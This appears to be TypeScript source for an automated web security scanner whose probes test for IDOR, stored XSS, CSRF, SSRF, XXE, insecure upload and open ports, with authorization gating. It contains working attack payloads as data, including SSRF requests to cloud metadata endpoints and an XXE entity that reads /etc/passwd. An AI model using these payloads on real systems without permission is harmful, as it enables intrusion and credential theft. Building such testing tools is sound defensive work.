        what: "If a value from a request reaches a shell, an attacker who can call the endpoint runs any program on the machine. The payload only asks the target to sleep; a measured delay means the command ran.",
        reading: hit
          ? `The payload added about ${sleepS}s to the answer, twice, at ${hit.where}. The value reached a command — treat as a real RCE and confirm by replaying with a longer sleep.`
          : `No payload delayed any answer across the ${pts.length} parameter(s) tested. Not a proof that no command path exists.`,
        proof: hit ? hit.proof.map(clean) : [],
      },
    ];
  },
};

const ID_NAME = /(^|[_-])(id|uid|uuid|user|users|account|acct|order|orders|invoice|doc|docs|file|files|num|no|key|pid|gid|ref|record)s?$/i;
const isIdLike = (name: string, value: string): boolean => ID_NAME.test(name) || /^\d+$/.test(value) || /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-/i.test(value);

/** Two bodies that are the same resource: identical, or near-identical in size and head (ignoring tiny diffs). */
function sameBody(a: string, b: string): boolean {
  if (a === b) return a.length > 0;
  if (a.length < 24) return false;
  return Math.abs(a.length - b.length) <= Math.max(4, a.length * 0.03) && a.slice(0, 200) === b.slice(0, 200);
}

/** A plain Exchange "nothing to test" finding for the access probe. */
const accessNil = (reading: string): AttackFinding => ({ probe: "broken-access", title: "Broken access control: nothing to test", severity: "info", verdict: "inconclusive", impact: "read", cwe: ["CWE-639", "CWE-284"], what: "Whether one account (or a signed-out visitor) can reach another account's objects.", reading, proof: [] });

/**
 * Broken object-level access (IDOR / BOLA): the heart of a real pentest. Using the sessions you gave, we
 * take an object the FIRST account can read (an id-like parameter) and ask for that same object as every
 * OTHER account and as a signed-out visitor. If they get the same record back, the server is handing out
 * data by id without checking who owns it. Needs at least one session; two or more to compare accounts.
 */
const ACCESS: Probe = {
  id: "broken-access",
  label: "Broken access control (IDOR / BOLA)",
  impact: "read",
  about: "can another account — or a signed-out visitor — read an object that is not theirs?",
  async run(send, base, { endpoints, identities }) {
    if (!identities.length) return [accessNil("No logged-in session was given, so access control was not tested. Paste at least one account's session headers (two or more to compare accounts).")];
    const owner = identities[0]!;
    const others = [...identities.slice(1), { name: "a signed-out visitor", headers: {} as Record<string, string> }];
    const idPoints = endpoints.flatMap((ep) => params(ep).filter((n) => isIdLike(n, baseValue(ep, n))).map((name) => ({ ep, name })));
    if (!idPoints.length) return [accessNil(`No object-id parameter (id, user, order…) was found across the ${endpoints.length} endpoint(s), so there was nothing to tamper for IDOR.`)];

    let gap: { where: string; who: string; proof: Exchange[] } | undefined;
    let tested = 0;
    for (const { ep, name } of idPoints) {
      const reqA = inject(ep, name, baseValue(ep, name), base);
      const resA = await send({ ...reqA, headers: { ...reqA.headers, ...owner.headers } });
      if (resA.status !== 200 || !resA.resBody) continue; // the owner must really have this object
      for (const b of others) {
        tested++;
        const resB = await send({ ...reqA, headers: { ...reqA.headers, ...b.headers } });
        if (resB.status === 200 && sameBody(resA.resBody, resB.resBody)) {
          gap = { where: at(ep, name), who: b.name, proof: [resA, resB] };
          break;
        }
      }
      if (gap) break;
    }
    return [
      {
        probe: this.id,
        title: gap ? `${gap.who} can read ${owner.name}'s object (${gap.where})` : "No object leaked across accounts",
        severity: gap ? "high" : "info",
        verdict: gap ? "vulnerable" : tested ? "blocked" : "inconclusive",
        impact: "read",
        cwe: ["CWE-639", "CWE-284", "CWE-862"],
        what: "Broken object-level access (IDOR/BOLA): the server returns a record by the id in the request without checking it belongs to the caller. An attacker just changes the id and reads other people's data.",
        reading: gap
          ? `Asking for ${owner.name}'s object as ${gap.who} returned the same data. The server does not check ownership. Confirm by reading a second id you know is not yours.`
          : tested
            ? `Across the ${idPoints.length} id parameter(s) tested, no other identity got back ${owner.name}'s object. Access held this time.`
            : `The ${owner.name} session returned no readable object (non-200 or empty) at the id parameters found, so there was nothing to cross-check.`,
        proof: gap ? gap.proof.map(clean) : [],
      },
    ];
  },
};

/**
 * Stored (persistent) XSS: a payload that is SAVED and later shown to others. We plant a unique marker in
 * every writable parameter, then re-read the crawled pages; if the marker comes back raw in HTML on any of
 * them, the payload is stored and will run in every visitor's browser — worse than reflected, since no
 * crafted link is needed. It writes to the target, so on a prod host it needs the destructive opt-in.
 */
const XSS_STORED: Probe = {
  id: "stored-xss",
  label: "Stored cross-site scripting (XSS)",
  impact: "write",
  about: "is a saved value shown to others without escaping, so script runs for every visitor?",
  async run(send, base, { endpoints }) {
    const pts = points2(endpoints);
    if (!pts.length) return [noPoints(this, "write", ["CWE-79"])];
    const marker = `phxs${Math.random().toString(36).slice(2, 9)}`;
    const payload = `${marker}<svg/onload=1>`;
    for (const { ep, name } of pts) await send(inject(ep, name, payload, base)); // plant it everywhere
    const paths = [...new Set(["/", ...endpoints.map((e) => e.path)])];
    let hit: { path: string; ex: Exchange } | undefined;
    for (const path of paths) {
      const ex = await send({ method: "GET", path, headers: SAME(base) });
      if (ex.resBody.includes(payload) && looksHtml(ex)) {
        hit = { path, ex };
        break;
      }
    }
    return [
      {
        probe: this.id,
        title: hit ? `A stored value is shown unescaped and runs for every visitor (${hit.path})` : "No planted payload came back stored",
        severity: hit ? "critical" : "info",
        verdict: hit ? "vulnerable" : "blocked",
        impact: "write",
        cwe: ["CWE-79"],
        what: "Stored XSS saves the attacker's script on the server; it then runs in the browser of everyone who views the page — no crafted link needed. It is the most damaging form of XSS.",
        reading: hit
          ? `A marker planted in a parameter came back raw inside the HTML at ${hit.path}. The value is stored and rendered unescaped. Confirm by loading that page and watching it execute.`
          : `The planted markers were not found reflected raw on any page re-read. Not a proof there is no stored XSS behind a step this crawler did not reach.`,
        proof: hit ? [clean(hit.ex)] : [],
      },
    ];
  },
};

const CSRF_TOKEN = /csrf|token|authenticity|nonce|xsrf|verif/i;

/**
 * Cross-site request forgery: a state-changing form that trusts the session cookie alone. If it has no
 * unpredictable token AND the cookie is not SameSite, another site can submit it on the victim's behalf.
 * We read the POST forms the crawler found and the cookie flags — no form is submitted.
 */
const CSRF: Probe = {
  id: "csrf",
  label: "Cross-site request forgery (CSRF)",
  impact: "read",
  about: "does a state-changing form rely on the cookie alone, with no anti-CSRF token?",
  async run(send, base, { endpoints }) {
    const forms = endpoints.filter((e) => e.method === "POST");
    if (!forms.length)
      return [{ probe: this.id, title: "No form to check for CSRF", severity: "info", verdict: "inconclusive", impact: "read", cwe: ["CWE-352"], what: this.about, reading: "The crawler found no POST form, so there was no state-changing form to check.", proof: [] }];
    const home = await send({ method: "GET", path: "/", headers: SAME(base) });
    const setCookie = home.resHeaders["set-cookie"] ?? "";
    const sameSite = /samesite=\s*(lax|strict)/i.test(setCookie);
    const open = forms.filter((f) => !Object.keys(f.body ?? {}).some((n) => CSRF_TOKEN.test(n)));
    const hit = open.length > 0 && !sameSite;
    return [
      {
        probe: this.id,
        title: hit ? `A form changes state with no CSRF token (${open.map((f) => f.path).join(", ")})` : "Forms carry a CSRF token or a SameSite cookie",
        severity: hit ? "medium" : "info",
        verdict: hit ? "vulnerable" : "blocked",
        impact: "read",
        cwe: ["CWE-352"],
        what: "Without an unpredictable token (or a SameSite cookie), a page an attacker controls can make the victim's browser submit a form to your site using their session — changing their data or settings.",
        reading: hit
          ? `POST form(s) ${open.map((f) => f.path).join(", ")} have no token field, and the session cookie is not SameSite. A cross-site page could submit them. Confirm by posting from another origin.`
          : forms.length
            ? "The POST forms found carry a token field, or the cookie is SameSite — cross-site submission is blocked."
            : "No state-changing form to forge.",
        proof: [clean(home)],
      },
    ];
  },
};

const URL_NAME = /url|uri|link|src|href|callback|webhook|dest|destination|target|feed|image|img|avatar|photo|load|fetch|proxy|site|domain|open|document|download|resource|endpoint|redirect|return|next/i;
const isUrlish = (name: string, value: string): boolean => URL_NAME.test(name) || /^https?:\/\//i.test(value);
const SSRF_PAYLOADS = ["http://169.254.169.254/latest/meta-data/", "http://metadata.google.internal/computeMetadata/v1/", "file:///etc/passwd", "http://127.0.0.1/"];
const SSRF_TELL = /root:[^:]*:0:0:|ami-id|instance-id|iam\/security-credentials|computeMetadata|meta-data\//i;

/**
 * Server-side request forgery: a URL parameter that makes the SERVER fetch an address the attacker picks —
 * internal services, the cloud metadata endpoint (credentials!), or local files. We feed those addresses
 * and look for their tell-tale content in the response. Without an out-of-band listener this catches the
 * cases where the fetched content comes back; blind SSRF needs a collaborator and is noted, not claimed.
 */
const SSRF: Probe = {
  id: "ssrf",
  label: "Server-side request forgery (SSRF)",
  impact: "read",
  about: "will a URL parameter make the server fetch an internal address, the metadata endpoint, or a file?",
  async run(send, base, { endpoints }) {
    const pts = points2(endpoints).filter(({ ep, name }) => isUrlish(name, baseValue(ep, name)));
    if (!pts.length) return [noPoints(this, "read", ["CWE-918"])];
    let hit: { where: string; ex: Exchange; payload: string } | undefined;
    for (const { ep, name } of pts) {
      const baseEx = await send(inject(ep, name, baseValue(ep, name), base));
      for (const payload of SSRF_PAYLOADS) {
        const ex = await send(inject(ep, name, payload, base));
        if (ex.status >= 200 && ex.status < 300 && SSRF_TELL.test(ex.resBody) && !SSRF_TELL.test(baseEx.resBody)) {
          hit = { where: at(ep, name), ex, payload };
          break;
        }
      }
      if (hit) break;
    }
    return [
      {
        probe: this.id,
        title: hit ? `A URL parameter makes the server fetch an internal address (${hit.where})` : "No URL parameter fetched an internal address",
        severity: hit ? "high" : "info",
        verdict: hit ? "vulnerable" : "blocked",
        impact: "read",
        cwe: ["CWE-918"],
        what: "SSRF turns the server into the attacker's proxy: it can reach internal services behind the firewall, read the cloud metadata endpoint (often leaking credentials), or read local files.",
        reading: hit
          ? `${hit.where} fetched ${hit.payload} and the response carried its content back. The server follows attacker-chosen URLs. Escalate to the metadata endpoint on a copy, carefully.`
          : `No URL parameter returned internal/metadata/file content across the ${pts.length} tested. Blind SSRF (no content returned) needs an out-of-band listener and is not covered here.`,
        proof: hit ? [clean(hit.ex)] : [],
      },
    ];
  },
};

const XXE_MARK = "PHXxxe42";
const XXE_INBAND = `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x "${XXE_MARK}">]><r>&x;</r>`;
const XXE_FILE = `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>`;

/**
 * XML external entity (XXE): an endpoint that parses XML and expands entities can be made to read local
 * files or reach internal URLs. We POST an XML body whose entity is a harmless marker; if the marker comes
 * back expanded, the parser is unsafe — then we try a file read to show the impact. We aim it at the seed
 * and at the POST endpoints the crawler found.
 */
const XXE: Probe = {
  id: "xxe",
  label: "XML external entity (XXE)",
  impact: "read",
  about: "does an endpoint parse XML and expand entities, so it can read files or reach internal URLs?",
  async run(send, base, { endpoints }) {
    const paths = [...new Set(["/", ...endpoints.filter((e) => e.method === "POST").map((e) => e.path)])];
    let hit: { path: string; ex: Exchange; file: boolean } | undefined;
    for (const path of paths) {
      const m = await send({ method: "POST", path, headers: { ...SAME(base), "content-type": "application/xml" }, body: XXE_INBAND });
      if (!m.resBody.includes(XXE_MARK)) continue; // the parser expanded our entity
      const f = await send({ method: "POST", path, headers: { ...SAME(base), "content-type": "application/xml" }, body: XXE_FILE });
      const file = /root:[^:]*:0:0:/.test(f.resBody);
      hit = { path, ex: file ? f : m, file };
      break;
    }
    return [
      {
        probe: this.id,
        title: hit ? `An endpoint expands XML entities${hit.file ? " and read a local file" : ""} (${hit.path})` : "No endpoint expanded an XML entity",
        severity: hit ? (hit.file ? "critical" : "high") : "info",
        verdict: hit ? "vulnerable" : "blocked",
        impact: "read",
        cwe: ["CWE-611"],
        what: "An XML parser that resolves external entities lets an attacker read local files (passwords, keys) and make the server reach internal services — often a path to full compromise.",
        reading: hit
          ? hit.file
            ? `${hit.path} expanded an external entity and returned the contents of /etc/passwd. This is a confirmed file read via XXE. Escalate carefully on a copy.`
            : `${hit.path} expanded our in-band entity (the marker came back), so the parser resolves entities. Try a SYSTEM file/URL entity to confirm impact on a copy.`
          : `No endpoint expanded an XML entity across the ${paths.length} path(s) tried. Endpoints that accept XML only behind a step the crawler missed are not covered.`,
        proof: hit ? [clean(hit.ex)] : [],
      },
    ];
  },
};

/** Build a multipart/form-data body with the form's text fields plus one uploaded file. */
function multipart(fields: Record<string, string>, field: string, filename: string, fileType: string, fileBody: string): { body: string; contentType: string } {
  const b = `----phx${Math.random().toString(36).slice(2)}`;
  let body = "";
  for (const [k, v] of Object.entries(fields)) body += `--${b}\r\nContent-Disposition: form-data; name="${k}"\r\n\r\n${v}\r\n`;
  body += `--${b}\r\nContent-Disposition: form-data; name="${field}"; filename="${filename}"\r\nContent-Type: ${fileType}\r\n\r\n${fileBody}\r\n--${b}--\r\n`;
  return { body, contentType: `multipart/form-data; boundary=${b}` };
}

/** Find where an uploaded file landed: a path or URL in the response that mentions our unique filename. */
function uploadedPath(body: string, marker: string): string | undefined {
  const rel = new RegExp(`(/[A-Za-z0-9_./~-]*${marker}[A-Za-z0-9_./~-]*)`).exec(body);
  if (rel) return rel[1];
  const abs = new RegExp(`https?://[^\\s"'<>]*${marker}[^\\s"'<>]*`).exec(body);
  if (abs) {
    try {
      const u = new URL(abs[0]);
      return u.pathname + u.search;
    } catch {
      /* not a URL */
    }
  }
  return undefined;
}

/**
 * Insecure file upload: an upload that accepts a script/HTML file and then stores or serves it. We upload an
 * .html carrying a marker through each file field the crawler found, then try to fetch it back — served with
 * a dangerous content type, it is stored XSS or worse. Writes to the target, so prod needs the destructive
 * opt-in; a loopback copy just runs.
 */
const UPLOAD: Probe = {
  id: "file-upload",
  label: "Insecure file upload",
  impact: "write",
  about: "does an upload accept a script/HTML file the server then stores or serves back?",
  async run(send, base, { endpoints }) {
    const forms = endpoints.filter((e) => e.files?.length);
    if (!forms.length)
      return [{ probe: this.id, title: "No file-upload form to test", severity: "info", verdict: "inconclusive", impact: "write", cwe: ["CWE-434"], what: this.about, reading: "The crawler found no form with a file input, so there was no upload to test.", proof: [] }];
    const marker = `phxup${Math.random().toString(36).slice(2, 8)}`;
    const filename = `${marker}.html`;
    const payload = `<html><body><script>/*${marker}*/</script>${marker}</body></html>`;
    let hit: { where: string; path: string; ex: Exchange; asHtml: boolean } | undefined;
    let accepted: { where: string; ex: Exchange } | undefined;
    for (const ep of forms) {
      for (const field of ep.files ?? []) {
        const { body, contentType } = multipart(ep.body ?? {}, field, filename, "text/html", payload);
        const qs = new URLSearchParams(ep.query).toString();
        const up = await send({ method: "POST", path: ep.path + (qs ? `?${qs}` : ""), headers: { ...SAME(base), "content-type": contentType }, body });
        if (up.status >= 400 || up.status === 0) continue;
        accepted ??= { where: `${field} in POST ${ep.path}`, ex: up };
        const path = uploadedPath(up.resBody, marker);
        if (!path) continue;
        const got = await send({ method: "GET", path, headers: SAME(base) });
        if (got.status === 200 && got.resBody.includes(marker)) {
          hit = { where: `${field} in POST ${ep.path}`, path, ex: got, asHtml: /text\/html/i.test(got.resHeaders["content-type"] ?? "") };
          break;
        }
      }
      if (hit) break;
    }
    const bad = hit ?? accepted;
    return [
      {
        probe: this.id,
        title: hit ? `An uploaded HTML file is served back${hit.asHtml ? " as HTML" : ""} (${hit.where})` : accepted ? `An upload accepted an HTML file (${accepted.where})` : "No upload accepted a dangerous file",
        severity: hit ? (hit.asHtml ? "critical" : "high") : accepted ? "medium" : "info",
        verdict: bad ? "vulnerable" : "blocked",
        impact: "write",
        cwe: ["CWE-434"],
        what: "An upload that accepts executable or HTML content, and serves it back, lets an attacker store script that runs for other visitors — or, if the server executes it, run code outright.",
        reading: hit
          ? hit.asHtml
            ? `The uploaded file was served from ${hit.path} as text/html — script in it runs in a visitor's browser (stored XSS via upload). Confirm by opening ${hit.path}.`
            : `The uploaded file was retrievable at ${hit.path}. Check whether a .html/.svg/.php is served or executed rather than downloaded.`
          : accepted
            ? `An HTML file was accepted by ${accepted.where} (no rejection by type). Find where it is served to confirm it runs; restrict accepted types and serve uploads as attachments.`
            : `No file upload accepted an HTML file, or none was retrievable, across the form(s) found.`,
        proof: bad ? [clean(bad.ex)] : [],
      },
    ];
  },
};

/** Common ports worth knowing about; `danger` marks services that should never face the public internet. */
const PORTS: { port: number; service: string; danger?: boolean }[] = [
  { port: 21, service: "FTP" }, { port: 22, service: "SSH" }, { port: 23, service: "Telnet", danger: true }, { port: 25, service: "SMTP" },
  { port: 53, service: "DNS" }, { port: 80, service: "HTTP" }, { port: 110, service: "POP3" }, { port: 143, service: "IMAP" },
  { port: 443, service: "HTTPS" }, { port: 445, service: "SMB", danger: true }, { port: 1433, service: "MSSQL", danger: true },
  { port: 1521, service: "Oracle", danger: true }, { port: 2375, service: "Docker API", danger: true }, { port: 3306, service: "MySQL", danger: true },
  { port: 3389, service: "RDP", danger: true }, { port: 5432, service: "PostgreSQL", danger: true }, { port: 5900, service: "VNC", danger: true },
  { port: 6379, service: "Redis", danger: true }, { port: 8080, service: "HTTP-alt" }, { port: 8443, service: "HTTPS-alt" },
  { port: 9200, service: "Elasticsearch", danger: true }, { port: 11211, service: "Memcached", danger: true }, { port: 27017, service: "MongoDB", danger: true },
];

/** A single TCP connect, resolved true if the port accepts a connection within the timeout. */
function tcpOpen(host: string, port: number, timeoutMs = 800): Promise<boolean> {
  return new Promise((resolve) => {
    const socket = tcpConnect({ host, port });
    let done = false;
    const fin = (v: boolean) => {
      if (done) return;
      done = true;
      socket.destroy();
      resolve(v);
    };
    socket.setTimeout(timeoutMs);
    socket.on("connect", () => fin(true));
    socket.on("timeout", () => fin(false));
    socket.on("error", () => fin(false));
  });
}

/**
 * Recon: which ports and services the target host exposes. A real attacker maps the surface before the
 * first request — an open database, admin or Docker port facing the internet is often the whole break-in.
 * Only the target's own host is scanned, and only when the run is allowed (loopback, or an authorized host).
 */
const RECON: Probe = {
  id: "open-ports",
  label: "Exposed ports and services (recon)",
  impact: "read",
  about: "which TCP ports and services are open on the target host?",
  async run(_send, origin) {
    const u = new URL(origin);
    const host = u.hostname;
    const selfPort = Number(u.port) || (u.protocol === "https:" ? 443 : 80);
    const scan = PORTS.some((p) => p.port === selfPort) ? PORTS : [...PORTS, { port: selfPort, service: "the target app" }];
    const open: { port: number; service: string; danger?: boolean }[] = [];
    await Promise.all(scan.map(async (p) => void ((await tcpOpen(host, p.port)) && open.push(p))));
    open.sort((a, b) => a.port - b.port);
    const loopback = isLoopback(host);
    const danger = open.filter((p) => p.danger);
    const hit = !loopback && danger.length > 0;
    const list = open.map((p) => `${p.port} (${p.service})`).join(", ");
    return [
      {
        probe: this.id,
        title: open.length ? `${open.length} open port(s): ${list}` : "No common port answered",
        severity: hit ? "high" : "info",
        verdict: hit ? "vulnerable" : open.length ? "blocked" : "inconclusive",
        impact: "read",
        cwe: ["CWE-200"],
        what: "Every open port is attack surface. Databases, caches, admin panels and the Docker API should never be reachable from the public internet — one open one is frequently the whole compromise.",
        reading: loopback
          ? `Open on this machine: ${list || "none of the common ports"}. These are your own services, expected on loopback; on a public host each would be exposed surface.`
          : hit
            ? `Reachable from outside: ${danger.map((p) => `${p.service} (:${p.port})`).join(", ")}. Sensitive services must sit behind the firewall or a VPN, never on the public internet.`
            : `Open: ${list || "none of the common ports"}. Only expected web ports answered.`,
        proof: [],
      },
    ];
  },
};

/** Site-wide probes: run once against the whole target, not per parameter. */
export const SITE_PROBES: Probe[] = [HEADERS, SENSITIVE, RECON];
/** phx-specific probes: the guard, folder confinement, and the known command points — only when the target IS phx. */
export const PHX_PROBES: Probe[] = [GUARD, CONFINE, CMDI];
/** Parameter probes: run against every endpoint the crawler found. */
export const POINT_PROBES: Probe[] = [XSS, XSS_STORED, REDIRECT, SQLI, SQLI_BLIND, SSTI, SSRF, XXE, UPLOAD, CMDI_PARAM, ACCESS, CSRF];
/** Everything, for callers (and tests) that just want the full list. */
export const PROBES: Probe[] = [...SITE_PROBES, ...PHX_PROBES, ...POINT_PROBES];

/**
 * Attacks that write to the target or run code on it. They are declared so the plan is visible, but
 * held until they are implemented AND the mode allows them (local copy, or authorized + destructive).
 */
export const HELD_PROBES: { id: string; label: string; impact: Impact; about: string }[] = [
  { id: "mask-bypass", label: "Make a secret or private IP escape redact.ts", impact: "read", about: "feed shapes that the mask may miss and see if they come back unmasked" },
  { id: "write-outside", label: "Write a file outside the project (cwd on PUT/POST)", impact: "write", about: "does the save route confine where a file lands?" },
];

export type AttackEvent =
  | { t: "target"; base: string; mode: Mode }
  | { t: "probe"; id: string; label: string; about: string; impact: Impact }
  | { t: "finding"; finding: AttackFinding }
  | { t: "held"; id: string; label: string; impact: Impact; reason: string }
  | { t: "surface"; pages: number; endpoints: number; isPhx: boolean; notes: string[] }
  | { t: "done"; total: number; vulnerable: number; probes: number };

/**
 * Is this target a phx install? A phx API route answers with its refuse message to a cross-site caller, and
 * with JSON to a same-origin one. Either tells us it is phx — so detection still works when the guard, the
 * very thing we are about to attack, is broken and lets the cross-site request straight through.
 */
async function detectPhx(send: Sender, origin: string): Promise<boolean> {
  const ex = await send({ method: "GET", path: "/api/conversations", headers: SAME(origin) });
  if (/use phx|phoenix-a/i.test(ex.resBody)) return true;
  return ex.status === 200 && /application\/json/i.test(ex.resHeaders["content-type"] ?? "");
}

/**
 * The autonomous run: target in, full report out. It fingerprints the target, maps the whole site with the
 * crawler, then attacks — site-wide probes once, phx-specific probes when it IS phx, and every parameter
 * probe across every endpoint found. Each step is emitted so a screen (or the CLI) shows the work live.
 */
export async function runAttack(target: Target, send: Sender, emit: (e: AttackEvent) => void, opts: { sleepS?: number; maxPages?: number } = {}): Promise<void> {
  emit({ t: "target", base: target.base, mode: modeOf(target.base) });

  // If we may not even read the target (a prod host with no authorization), send nothing — not even the
  // fingerprint or the crawl. Hold the whole plan, with the reason, so the user sees what would have run.
  if (!attackAllowed(target, "read").ok) {
    const seen = new Set<string>();
    for (const p of [...SITE_PROBES, ...PHX_PROBES, ...POINT_PROBES]) {
      if (seen.has(p.id)) continue;
      seen.add(p.id);
      const a = attackAllowed(target, p.impact);
      emit({ t: "held", id: p.id, label: p.label, impact: p.impact, reason: a.ok ? "" : a.reason });
    }
    for (const h of HELD_PROBES) {
      const a = attackAllowed(target, h.impact);
      emit({ t: "held", id: h.id, label: h.label, impact: h.impact, reason: a.ok ? "declared, not implemented yet" : a.reason });
    }
    emit({ t: "done", total: 0, vulnerable: 0, probes: 0 });
    return;
  }

  const identities = target.identities ?? [];
  const isPhx = await detectPhx(send, target.base).catch(() => false);
  // Crawl as the first account if one was given, so the spider sees what that account sees (its own objects).
  const surface = await crawl(target.url, send, { maxPages: opts.maxPages, headers: identities[0]?.headers }).catch(() => ({ endpoints: [], pages: 0, seen: 0, notes: ["the crawl failed"] }));
  emit({ t: "surface", pages: surface.pages, endpoints: surface.endpoints.length, isPhx, notes: surface.notes });

  const probeOpts: ProbeOpts = { sleepS: opts.sleepS ?? 3, endpoints: surface.endpoints, identities };
  // Site-wide, then phx-only (if phx), then every parameter probe. When it is phx, the phx command probe
  // already covers execution, so the generic one (same id) is left out to avoid a duplicate finding.
  const plan = [...SITE_PROBES, ...(isPhx ? PHX_PROBES : []), ...(isPhx ? POINT_PROBES.filter((p) => p.id !== "command-injection") : POINT_PROBES)];

  let total = 0;
  let vulnerable = 0;
  let probes = 0;
  for (const probe of plan) {
    const allowed = attackAllowed(target, probe.impact);
    if (!allowed.ok) {
      emit({ t: "held", id: probe.id, label: probe.label, impact: probe.impact, reason: allowed.reason });
      continue;
    }
    probes++;
    emit({ t: "probe", id: probe.id, label: probe.label, about: probe.about, impact: probe.impact });
    let findings: AttackFinding[];
    try {
      findings = await probe.run(send, target.base, probeOpts);
    } catch (error) {
      findings = [
        {
          probe: probe.id,
          title: `${probe.label}: the probe itself failed`,
          severity: "info",
          verdict: "inconclusive",
          impact: probe.impact,
          cwe: [],
          what: probe.about,
          reading: `The probe errored, so nothing was tested: ${error instanceof Error ? error.message : String(error)}`,
          proof: [],
        },
      ];
    }
    for (const finding of findings) {
      // Verification: re-run the probe for anything that got in. A real hole gets in again; a fluke does not.
      if (finding.verdict === "vulnerable") {
        const again = await probe.run(send, target.base, probeOpts).catch(() => [] as AttackFinding[]);
        finding.verified = again.some((g) => g.verdict === "vulnerable");
        vulnerable++;
      }
      emit({ t: "finding", finding });
      total++;
    }
  }
  for (const h of HELD_PROBES) {
    const allowed = attackAllowed(target, h.impact);
    emit({ t: "held", id: h.id, label: h.label, impact: h.impact, reason: allowed.ok ? "declared, not implemented yet" : allowed.reason });
  }
  emit({ t: "done", total, vulnerable, probes });
}
